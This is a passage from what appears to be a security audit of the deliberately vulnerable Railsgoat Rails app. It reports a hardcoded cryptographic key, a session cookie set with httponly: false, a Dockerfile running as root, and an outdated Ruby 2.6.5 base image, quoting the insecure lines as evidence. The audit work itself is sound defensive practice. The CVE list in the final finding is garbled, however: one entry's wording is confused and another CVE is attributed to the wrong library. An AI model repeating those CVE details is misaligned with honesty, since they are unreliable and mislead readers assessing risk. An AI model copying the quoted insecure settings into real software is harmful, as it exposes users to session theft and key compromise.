### [LOW] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321
- **Evidence**:
```
  15  else
  16    KEY = "123456789101112123456789101112123456789101112"
  17  end
```
- **Explanation**: A cryptographic key is hardcoded directly in the source repository for all non-production environments. Anyone with access to the codebase (including leaked or public repositories) knows the key, so any data encrypted with it (e.g., cookies, tokens, encrypted columns) can be decrypted or forged by an attacker. Additionally, because `KEY` is only defined in the `else` branch, running in production would raise `NameError` or fall back to undefined behavior depending on usage. The key should be supplied via environment variables or Rails encrypted credentials (`Rails.application.credentials`) in all environments, not committed to source. Severity is LOW here only because the production branch intentionally leaves it unset; in a real application where the same pattern ships to production, this would be HIGH/CRITICAL.

## config/initializers/session_store.rb

### [HIGH] Session cookie without HttpOnly flag enables theft via XSS
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, which makes it readable by client-side JavaScript (`document.cookie`). Any XSS vulnerability elsewhere in the application — even a minor one — allows an attacker to exfiltrate the `_railsgoat_session` cookie and hijack the victim's authenticated session. Since this is a cookie store, the cookie also contains the serialized session data itself, so stealing it grants full access to the victim's session. The flag should be removed (HttpOnly is the default) so the cookie is inaccessible to JavaScript.

## openshift-configs/Dockerfile

### [MEDIUM] Container runs as root (no USER directive)
- **File**: `openshift-configs/Dockerfile:1-10`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN bundle install --with=openshift
ADD . /myapp
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile never declares a `USER`, so the image's default user is `root` (UID 0). If this image is deployed on a platform that does not enforce a random non-root UID (e.g., plain Docker/Kubernetes without a `runAsNonRoot` securityContext, or OpenShift with a privileged SCC), the application runs with full root privileges inside the container. Any code execution vulnerability (RCE, SSRF-to-local-metadata abuse, path traversal write) then yields root in the container, easing container escape or tampering with the image filesystem. The `chgrp -R 0` / `chmod g+rwX` lines show the image was prepared for arbitrary-UID operation, but the default `USER` was still not set, leaving the root fallback in place on non-OpenShift runtimes.

### [MEDIUM] End-of-life base image with known vulnerabilities (Ruby 2.6.5)
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6 reached end-of-life on 2022-03-31 and version 2.6.5 specifically is affected by multiple published CVEs in the Ruby interpreter and its bundled libraries (e.g., CVE-2021-41817 date-parsing ReDoS, CVE-2021-31821 / CVE-2021-31820 RExec-related bugs in 2.6.7 fixes, REXML DoS CVE-2019-16163 affecting this line). The `debian:buster`-based layers beneath it are also long out of security support, so `apt-get install` pulls unpatched packages. An attacker can exploit any of the known interpreter/library vulnerabilities reachable through the application (e.g., ReDoS against date/REXML parsing endpoints) to cause denial of service or, for some CVEs, memory corruption/execution. The image should be rebased on a currently supported Ruby release.
